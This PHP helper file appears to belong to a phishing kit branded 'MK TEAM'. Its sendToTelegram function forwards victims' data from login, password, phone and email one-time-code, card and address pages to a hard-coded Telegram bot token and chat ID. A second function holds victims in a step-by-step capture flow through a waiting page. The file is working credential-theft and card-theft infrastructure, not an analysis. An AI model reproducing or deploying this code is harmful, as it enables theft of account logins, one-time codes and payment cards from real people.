<?php
// includes/functions.php

require_once __DIR__ . '/db.php';

/**
 * Generate a URL with ?session_id=...
 */
function generatePageUrl($page, $sessionId) {
    return $page . '?session_id=' . urlencode($sessionId);
}

/**
 * Send a message to Telegram with "MK TEAM" subject + an icon for each pageName,
 * skipping if your bot token or chat ID are placeholders.
 */
function sendToTelegram($message, $pageName = '', $sessionId = '') {
    // Replace with your actual bot token + chat ID
    $botToken = "7745426862:AAGp7JKurQ0XfXEJpU2dVTNG_0E72sHBxkg";
    $chatId   = "6658986863";

    // Skip if placeholders or empty
    if (
        $botToken === "any" ||
        $chatId   === "any"  ||
        empty($botToken) || 
        empty($chatId)
    ) {
        return; // do nothing
    }

    // Pick an icon
    $icon = '';
    switch ($pageName) {
        case 'login':     $icon = "\xF0\x9F\x91\xA5"; break; // user
        case 'password':  $icon = "\xF0\x9F\x94\x91"; break; // key
        case 'phone_otp': $icon = "\xF0\x9F\x93\xB1"; break; // phone
        case 'card':      $icon = "\xF0\x9F\x92\xB3"; break; // credit card
        case 'address':   $icon = "\xF0\x9F\x93\x8D"; break; // memo
        case 'email_otp': $icon = "\xE2\x9C\x89";     break; // envelope
        case 'success':   $icon = "\xF0\x9F\x8E\x89"; break; // party popper
        default:          $icon = "\xF0\x9F\x94\x92"; break; // lock
    }

    // Subject line with "MK TEAM"
    $subject = "MK TEAM " . strtoupper($pageName);

    // Build final text
    // Example:
    // MK TEAM PASSWORD 🔑 [Session: sess_abc123]
    // User's data...
    $text  = "$subject $icon [Session: $sessionId]\n";
    $text .= $message;

    // Send to Telegram
    $url = "https://api.telegram.org/bot$botToken/sendMessage";
    $params = [
        'chat_id' => $chatId,
        'text'    => $text
    ];

    @file_get_contents($url . "?" . http_build_query($params));
}

/**
 * OPTIONAL: Prevent user from going back in the flow
 */
function enforceSessionStep($sess, $expectedStatus) {
    if (!$sess) return;
    $currentStatus = $sess['status'] ?? '';
    if ($currentStatus !== $expectedStatus) {
        header('Location: ' . generatePageUrl('waiting.php', $sess['session_id']));
        exit;
    }
}
